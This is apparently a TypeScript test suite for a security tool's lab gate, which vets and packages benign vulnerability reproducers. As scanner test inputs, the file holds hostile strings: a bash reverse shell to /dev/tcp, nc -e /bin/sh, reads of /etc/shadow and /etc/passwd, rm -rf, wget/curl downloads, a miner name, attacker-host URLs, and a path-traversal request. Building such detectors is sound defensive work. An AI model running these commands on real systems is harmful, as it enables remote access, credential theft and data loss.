/**
 * The lab kit gate: code decides mode and state from quoted evidence, the
 * operator's target and the reproducer; the scan blocks without downgrading;
 * the files are code's, with a digest that follows their content.
 */

import assert from "node:assert/strict"
import { describe, test } from "node:test"

import type { Observable } from "../src/threat-hunting/planning/exploit-observables.ts"
import {
  artifactDigest,
  assessLab,
  compareVersions,
  parseTarget,
  renderHttpPoc,
  scanReproducer,
  sha256,
  validateEvidence,
  versionAffected,
  type LabTarget,
} from "../src/threat-hunting/planning/poc-lab.ts"
import { researchSource, type ResearchDossier } from "../src/threat-hunting/planning/poc-research.ts"

const DIGEST = `sha256:${"a".repeat(64)}`
const IMAGE: LabTarget = { strategy: "image", image: "vulhub/widget:2.3.0", digest: DIGEST, port: 8080, version: "2.3.0" }
const MECHANISM = "the file parameter is joined to the web root without normalisation"
const TRIGGER = "a request to /download?file=../../etc/hostname returns the file"
const DOSSIER: ResearchDossier = {
  cveId: "CVE-2024-12345",
  cwe: ["CWE-22"],
  affected: [{ product: "acme widget", versions: [], ranges: [{ introduced: "2.0.0", fixed: "2.3.1" }] }],
  references: [],
  sources: [researchSource("advisory", "analyst-input", `Widget: ${MECHANISM}. Proof: ${TRIGGER}.`), researchSource("nvd", "nvd", "Path traversal in Acme Widget before 2.3.1.")],
  publicPocFound: false,
  sourceQuality: "medium",
  fetchedAt: "2026-11-13T00:00:00.000Z",
  failures: [],
}
const OBSERVABLES: Observable[] = [{ stage: "attack", kind: "uri-path", value: "/download", quote: "a request to /download" }]
const STEPS = [{ method: "GET", path: "/download?file=../../tmp/${MARKER}", headers: [["Accept", "*/*"]], body: null }]
const ANSWER = {
  feasibility: "benign-reproducer",
  reason: "the advisory gives the parameter and a harmless file to read",
  missingRequirements: [],
  evidence: [
    { kind: "vulnerability-mechanism", sourceId: "advisory", quote: MECHANISM },
    { kind: "trigger-condition", sourceId: "advisory", quote: TRIGGER },
  ],
  title: "Widget path traversal",
  form: "http-request",
  steps: STEPS,
  proof: "file-marker",
  assumptions: ["the target serves on /"],
}
/** `null`: no target given. */
const assess = (answer: Record<string, unknown>, target: LabTarget | null = IMAGE, dossier = DOSSIER) =>
  assessLab({ answer, dossier, ...(target === null ? {} : { target }), cveId: "CVE-2024-12345", labId: "7", observables: OBSERVABLES })

describe("the lab gate", () => {
  test("proposes a benign reproducer with code-rendered files when every condition holds", () => {
    const outcome = assess(ANSWER)
    assert.equal(outcome.state, "proposed")
    assert.equal(outcome.mode, "benign-reproducer")
    assert.deepEqual(outcome.files.map((file) => file.path), ["README.md", "poc.py", "compose.yaml", "commands.sh", "expected.json", "assessment.json", "research.json", "safety-report.json"])
    const poc = outcome.files.find((file) => file.path === "poc.py")!.content
    assert.match(poc, /no line of this file was written by a model/)
    assert.match(poc, /os\.environ\["TARGET_URL"\]/)
    assert.ok(!outcome.files.some((file) => /\|\s*(stats|tstats|search)\b|index=/.test(file.content)), "no file holds SPL")
  })

  test("drops a quote that is not in the source it names", () => {
    const { kept, dropped } = validateEvidence([
      { kind: "trigger-condition", sourceId: "nvd", quote: TRIGGER },
      { kind: "trigger-condition", sourceId: "ghsa", quote: TRIGGER },
      { kind: "made-up", sourceId: "advisory", quote: TRIGGER },
      { kind: "trigger-condition", sourceId: "advisory", quote: "  A REQUEST to /download?file=../../etc/hostname   returns the file " },
    ], DOSSIER)
    assert.equal(dropped, 3)
    assert.deepEqual(kept.map((entry) => entry.sourceId), ["advisory"])
  })

  test("makes no kit when any condition for a reproducer is missing", () => {
    const cases: [string, Record<string, unknown>, LabTarget | null][] = [
      ["no mechanism", { ...ANSWER, evidence: [ANSWER.evidence[1]] }, IMAGE],
      ["mechanism quoted from the wrong source", { ...ANSWER, evidence: [{ ...ANSWER.evidence[0], sourceId: "nvd" }, ANSWER.evidence[1]] }, IMAGE],
      ["no target", ANSWER, null],
      ["no version", ANSWER, { strategy: "external" }],
      ["version outside the range", ANSWER, { ...IMAGE, version: "2.3.1" }],
      ["version not comparable", ANSWER, { ...IMAGE, version: "2.3.0-rc1" }],
      ["no reproducer", { ...ANSWER, steps: [] }, IMAGE],
      ["nothing quoted", { ...ANSWER, evidence: [ANSWER.evidence[0]] }, IMAGE],
    ]
    for (const [name, answer, target] of cases) {
      const outcome = assess(answer, target)
      assert.equal(outcome.mode, "insufficient-evidence", name)
      assert.equal(outcome.state, "inconclusive", name)
      assert.deepEqual(outcome.files, [], name)
    }
  })

  test("never grants more than the model judged: its own insufficient-evidence stands, whatever it quoted", () => {
    for (const feasibility of ["insufficient-evidence", "certainly", undefined]) {
      const outcome = assess({ ...ANSWER, feasibility })
      assert.equal(outcome.state, "inconclusive", String(feasibility))
      assert.equal(outcome.mode, "insufficient-evidence")
      assert.deepEqual(outcome.files, [])
    }
    assert.match(assess({ ...ANSWER, feasibility: "insufficient-evidence" }).reason, /the model judged the evidence insufficient/)
  })

  test("needs a quote naming the version when no record lists affected versions", () => {
    const bare = { ...DOSSIER, affected: [], sources: [...DOSSIER.sources, researchSource("analyst-1", "analyst-input", "Tested on widget 2.3.0 only.")] }
    assert.equal(assess(ANSWER, IMAGE, bare).mode, "insufficient-evidence")
    const quoted = { ...ANSWER, evidence: [...ANSWER.evidence, { kind: "affected-version", sourceId: "analyst-1", quote: "tested on widget 2.3.0 only" }] }
    assert.equal(assess(quoted, IMAGE, bare).mode, "benign-reproducer")
  })

  test("blocks a reproducer the scan stops and never downgrades it", () => {
    const outcome = assess({ ...ANSWER, steps: [{ method: "POST", path: "/run", headers: [], body: "cmd=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" }] })
    assert.equal(outcome.state, "blocked")
    assert.equal(outcome.mode, "benign-reproducer")
    assert.deepEqual(outcome.files, [])
    assert.match(outcome.reason, /reverse shell/)
  })

  test("reads back only the fields of the contract", () => {
    const outcome = assess({ ...ANSWER, mode: "benign-reproducer", state: "approved", verified: true, target: { strategy: "external" }, marker: "x" })
    assert.equal(outcome.state, "proposed")
    const assessment = JSON.parse(outcome.files.find((file) => file.path === "assessment.json")!.content) as Record<string, unknown>
    assert.deepEqual(assessment["target"], IMAGE)
    assert.equal(assessment["verified"], undefined)
    assert.equal(assessment["marker"], undefined)
  })
})

describe("the operator's target", () => {
  test("leaves out a header the client sets itself rather than refusing the reproducer", () => {
    const outcome = assess({ ...ANSWER, steps: [{ ...STEPS[0], headers: [["Host", "<HOST_1>:8080"], ["Accept", "*/*"]] }] })
    assert.equal(outcome.mode, "benign-reproducer")
    assert.doesNotMatch(outcome.files.find((file) => file.path === "poc.py")!.content, /HOST_1/)
  })

  test("needs an image with a digest and a port", () => {
    assert.equal(parseTarget({ strategy: "image", image: "vulhub/widget:2.3.0", port: 80 }).ok, false)
    assert.equal(parseTarget({ strategy: "image", image: "vulhub/widget:2.3.0", digest: "sha256:abc", port: 80 }).ok, false)
    assert.equal(parseTarget({ strategy: "image", image: "Bad Image", digest: DIGEST, port: 80 }).ok, false)
    assert.equal(parseTarget({ strategy: "image", image: "vulhub/widget:2.3.0", digest: DIGEST, port: 0 }).ok, false)
    assert.equal(parseTarget({ strategy: "mock" }).ok, false)
    assert.deepEqual(parseTarget({ strategy: "image", image: "vulhub/widget:2.3.0", digest: DIGEST, port: 8080, version: "2.3.0" }), { ok: true, target: IMAGE })
    // A kit is a reproducer: no target, or no version for the gate to check, is refused before any model is asked.
    assert.equal(parseTarget(undefined).ok, false)
    assert.equal(parseTarget({ strategy: "external" }).ok, false)
    assert.equal(parseTarget({ strategy: "image", image: "vulhub/widget:2.3.0", digest: DIGEST, port: 8080 }).ok, false)
  })

  test("never keeps an external target's URL", () => {
    assert.deepEqual(parseTarget({ strategy: "external", url: "http://10.0.0.5:8080", version: "2.3.0" }), { ok: true, target: { strategy: "external", version: "2.3.0" } })
    const outcome = assess(ANSWER, { strategy: "external", version: "2.3.0" })
    assert.equal(outcome.mode, "benign-reproducer")
    assert.ok(!outcome.files.some((file) => file.path === "compose.yaml"))
    assert.match(outcome.files.find((file) => file.path === "README.md")!.content, /does not isolate an external target/)
  })
})

describe("versions", () => {
  test("compares dotted numbers and gives up on anything else", () => {
    assert.equal(compareVersions("2.3.0", "2.3"), 0)
    assert.equal(compareVersions("v2.10", "2.9"), 1)
    assert.equal(compareVersions("1.0.0-beta", "1.0.0"), undefined)
  })

  test("places a version in listed versions and ranges", () => {
    assert.equal(versionAffected("1.4", [{ versions: ["1.4"], ranges: [] }]), true)
    assert.equal(versionAffected("2.3.0", [{ versions: [], ranges: [{ lastAffected: "2.3.0" }] }]), true)
    assert.equal(versionAffected("1.9", [{ versions: [], ranges: [{ introduced: "2.0", fixed: "2.3.1" }] }]), false)
    assert.equal(versionAffected("2.1", [{ versions: [], ranges: [{ introduced: "2.0", fixed: "2.3.1-patch" }] }]), undefined)
  })
})

describe("the static scan", () => {
  const script = (body: string) => scanReproducer({ form: "python-script", proof: "response-marker", script: body })
  const GOOD = 'import os, urllib.request\nURL = os.environ["TARGET_URL"]\nMARK = "splunkth-lab-" + os.environ["CORRELATION_ID"]\nurllib.request.urlopen(URL + "/x?m=" + MARK)\n'

  test("passes a script that reads its target and marker from the environment, and says that proves nothing", () => {
    assert.deepEqual(script(GOOD), { passed: true, notAProof: true, findings: [] })
    assert.deepEqual(script(`${GOOD}import http.client, base64 as b\nfrom urllib import parse\n`).findings, [])
  })

  test("stops each group it looks for", () => {
    const cases: [string, RegExp][] = [
      [`${GOOD}import subprocess\n`, /imports subprocess/],
      [`${GOOD}from ctypes import cdll\n`, /imports ctypes/],
      [`${GOOD}os.system("id")\n`, /os call/],
      [`${GOOD}eval("1")\n`, /eval/],
      [`${GOOD}x = __import__("pty")\n`, /dynamic import/],
      [`${GOOD}u = "http://evil.example/x"\n`, /holds a URL/],
      [`${GOOD}h = "10.1.2.3"\n`, /IP address/],
      [`${GOOD}h = "attacker.com"\n`, /host name/],
      ['import os\nprint(os.environ["CORRELATION_ID"])\n', /does not read TARGET_URL/],
      [`${GOOD}b = "${"A".repeat(201)}"\n`, /encoded blob/],
      [`${GOOD}c = "wget x; crontab -l"\n`, /download/],
      [`${GOOD}c = "cat /etc/shadow"\n`, /credential reading/],
      [`${GOOD}c = "rm -rf /var/www"\n`, /deletion/],
      [`${GOOD}c = "xmrig"\n`, /miner/],
      // An import is one wherever it stands in a line, and http is allowed only as http.client.
      [`${GOOD}x = 1; import ftplib\n`, /imports ftplib/],
      [`${GOOD}if True: import telnetlib\n`, /imports telnetlib/],
      [`${GOOD}import http.server\n`, /imports http\.server/],
      [`${GOOD}data = open("/etc/hostname").read()\n`, /a local file/],
      // Commands a proof has no use for.
      [`${GOOD}c = "cat /etc/passwd; env; ls -la /root"\n`, /reading a file with a command/],
      [`${GOOD}c = "ps aux"\n`, /listing the target/],
    ]
    for (const [body, finding] of cases) {
      const report = script(body)
      assert.equal(report.passed, false, String(finding))
      assert.ok(report.findings.some((entry) => finding.test(entry)), `${finding}: ${report.findings.join("; ")}`)
    }
  })

  test("passes a script that indexes and slices: only a bracketed IPv6 address reads as one", () => {
    assert.deepEqual(script(`${GOOD}parts = URL.split("/")\nprint(parts[0], parts[1:], parts[:100], parts[-1])\n`).findings, [])
    assert.ok(script(`${GOOD}h = "[2001:db8::1]"\n`).findings.some((entry) => /IP address/.test(entry)))
    assert.ok(script(`${GOOD}h = "[::1]"\n`).findings.some((entry) => /IP address/.test(entry)))
  })

  test("stops os under another name, where its calls no longer read as os.<name>", () => {
    for (const body of ['from os import system\nsystem("id")\n', 'import os as o\no.system("id")\n', "import socket, os as o\n", "from os import dup2, execv\n"]) {
      const report = script(`${GOOD}${body}`)
      assert.equal(report.passed, false, body)
      assert.ok(report.findings.some((entry) => /os under another name/.test(entry)), `${body}: ${report.findings.join("; ")}`)
    }
  })

  test("reads a step URL-decoded too: a path holds no space, so a command in one is always encoded", () => {
    const scan = (path: string) => scanReproducer({ form: "http-request", proof: "command-output", steps: [{ method: "GET", path, headers: [], body: null }] })
    const cases: [string, RegExp][] = [
      ["/cgi?c=rm%20-rf%20/tmp/x", /deletion/],
      ["/cgi?c=rm+-rf+/tmp/x", /deletion/],
      ["/cgi?c=bash%20-i", /interactive shell/],
      ["/cgi?c=nc%20-e%20/bin/sh", /reverse shell/],
      ["/cgi?c=cat%20/etc/passwd", /reading a file/],
      // One escape that is not one hides nothing of the rest.
      ["/cgi?p=100%&c=bash%20-i", /interactive shell/],
      ["/r?u=http%3A%2F%2Fevil.com%2Fa&p=100%", /points at evil\.com/],
    ]
    for (const [path, finding] of cases) {
      const report = scan(path)
      assert.ok(report.findings.some((entry) => finding.test(entry)), `${path}: ${report.findings.join("; ")}`)
    }
    assert.deepEqual(scan("/cgi?c=id&m=${MARKER}&q=a+b%20c").findings, [])
  })

  test("lets a step point at the lab and stops one that points outside it", () => {
    const scan = (text: string) => scanReproducer({ form: "http-request", proof: "response-marker", steps: [{ method: "GET", path: `/r?url=${text}`, headers: [], body: null }] })
    for (const inside of ["http%3A%2F%2Flocalhost%3A3000%5C%40127.0.0.1%3A3000%2F${MARKER}", "http://target:8080/x", "ldap://10.0.0.5:1389/a", "http://www.example.com/", "//no-scheme/path", "version=2.4.49"]) {
      assert.deepEqual(scan(inside).findings, [], inside)
    }
    for (const [outside, host] of [["ldap://attacker.evil-site.com/a", "attacker.evil-site.com"], ["http%3A%2F%2F8.8.8.8%2Fx", "8.8.8.8"], ["http://user@collab.oast.fun/", "collab.oast.fun"], ["//evil.net/x", "evil.net"]] as const) {
      const report = scan(outside)
      assert.equal(report.passed, false, outside)
      assert.ok(report.findings.some((finding) => finding.includes(`points at ${host}, outside the lab`)), report.findings.join("; "))
    }
  })

  test("refuses a step whose command is not a proof: it reads or lists the target", () => {
    const scan = (body: string) => scanReproducer({ form: "http-request", proof: "command-output", steps: [{ method: "POST", path: "/run", headers: [], body }] })
    assert.deepEqual(scan("echo; id; echo ${MARKER}; whoami; hostname; uname -a; touch /tmp/${MARKER}").findings, [])
    assert.equal(scan("cmd=cat /etc/passwd; env; ls -la /root").passed, false)
  })

  test("scans the steps of an http-request reproducer for what they send", () => {
    const steps = [{ method: "POST" as const, path: "/x", headers: [] as [string, string][], body: "c=curl -o /tmp/a http://x" }]
    assert.equal(scanReproducer({ form: "http-request", proof: "command-output", steps }).passed, false)
  })
})

describe("the kit's files", () => {
  test("a compose file isolates the target: internal network, no ports, nothing privileged", () => {
    const compose = assess(ANSWER).files.find((file) => file.path === "compose.yaml")!.content
    assert.match(compose, /internal: true/)
    assert.match(compose, new RegExp(`image: vulhub/widget:2\\.3\\.0@${DIGEST}`))
    assert.match(compose, /image: python:3\.12-slim/)
    assert.match(compose, /cap_drop: \[ALL\]/)
    assert.match(compose, /no-new-privileges:true/)
    for (const forbidden of [/\bports:/, /privileged/, /network_mode/, /pid:/, /docker\.sock/]) assert.doesNotMatch(compose, forbidden)
  })

  test("an image kit waits for the target to listen and takes it down however the run ends", () => {
    const commands = assess(ANSWER).files.find((file) => file.path === "commands.sh")!.content
    assert.match(commands, /trap 'docker compose down' EXIT/)
    const [up, wait, run] = ["docker compose up -d target", "socket.create_connection", "docker compose run --rm client\n"].map((text) => commands.indexOf(text))
    assert.ok(up! >= 0 && wait! > up! && run! > wait!, commands)
    const external = assess(ANSWER, { strategy: "external", version: "2.3.0" }).files.find((file) => file.path === "commands.sh")!.content
    assert.doesNotMatch(external, /docker/)
  })

  test("renders steps as data, with the marker on every User-Agent", () => {
    const poc = renderHttpPoc([{ method: "POST", path: "/a", headers: [["X-A", "\"';\n"]], body: "x=${MARKER}" }])
    assert.match(poc, /STEPS = json\.loads\("/)
    assert.match(poc, /headers\[agent\] = \(headers\.get\(agent, ""\) \+ " " \+ MARKER\)/)
    assert.doesNotMatch(poc, /^\s*x=/m)
  })

  test("makes no files without a target: a kit is only ever a reproducer", () => {
    const outcome = assess(ANSWER, null)
    assert.equal(outcome.mode, "insufficient-evidence")
    assert.deepEqual(outcome.files, [])
  })

  test("the digest is stable and follows every file", () => {
    const files = [{ path: "b", sha256: sha256("2") }, { path: "a", sha256: sha256("1") }]
    assert.equal(artifactDigest(files), artifactDigest([...files].reverse()))
    assert.notEqual(artifactDigest(files), artifactDigest([files[0]!, { path: "a", sha256: sha256("1!") }]))
  })
})
